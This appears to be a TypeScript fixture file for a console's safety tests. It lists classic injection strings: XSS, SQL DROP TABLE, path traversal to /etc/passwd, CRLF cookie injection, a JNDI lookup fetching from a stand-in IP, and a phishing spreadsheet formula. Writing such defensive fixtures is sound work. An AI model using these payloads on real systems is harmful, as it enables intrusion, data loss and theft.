/**
 * Hostile fixtures: attacker-controlled strings the mock puts in a few sessions (request lines,
 * headers, user agents, file names, credentials, commands, payload bytes). The console's safety
 * tests render these sessions and assert that nothing is interpreted: no markup, no link target,
 * no file name and no query is built from them except through the safe helpers.
 *
 * None of them does anything when treated as data; each is a classic shape of injection.
 */

export const HOSTILE = {
  /** Markup that runs script when rendered as HTML. */
  markup: '<img src=x onerror="alert(1)"><script>alert(document.cookie)</script>',
  /** A link target that runs script. */
  scriptUrl: 'javascript:alert(document.domain)',
  /** Attribute break-out. */
  attribute: '" autofocus onfocus="alert(1)" x="',
  /** Path traversal in a file name. */
  traversal: '../../../../etc/passwd',
  /** Right-to-left override disguising an extension. */
  bidiFileName: 'invoice‮txt.exe',
  /** Query injection. */
  sqlInjection: "' OR 1=1; DROP TABLE sessions; --",
  /** Filter grammar injection (unbalanced quotes and operators). */
  filterInjection: 'x" OR source.ip:* OR "',
  /** Header injection. */
  crlf: 'curl/8.5.0\r\nSet-Cookie: rsh_session=stolen\r\nX-Injected: 1',
  /** Terminal escape sequences (title change, clear screen, colour). */
  terminalEscape: '\u001b]0;owned\u0007\u001b[2J\u001b[31mred\u001b[0m',
  /** Template injection. */
  template: '${jndi:ldap://198.51.100.66/a}{{7*7}}<%= 7*7 %>',
  /** Formula injection for spreadsheet exports. */
  formula: '=HYPERLINK("https://phish.example/","open")',
  /** Null byte and control characters. */
  control: 'admin\u0000\u0008\u007f',
} as const;

export type HostileKey = keyof typeof HOSTILE;

/** Every hostile string, for assertions. */
export const HOSTILE_VALUES: readonly string[] = Object.values(HOSTILE);
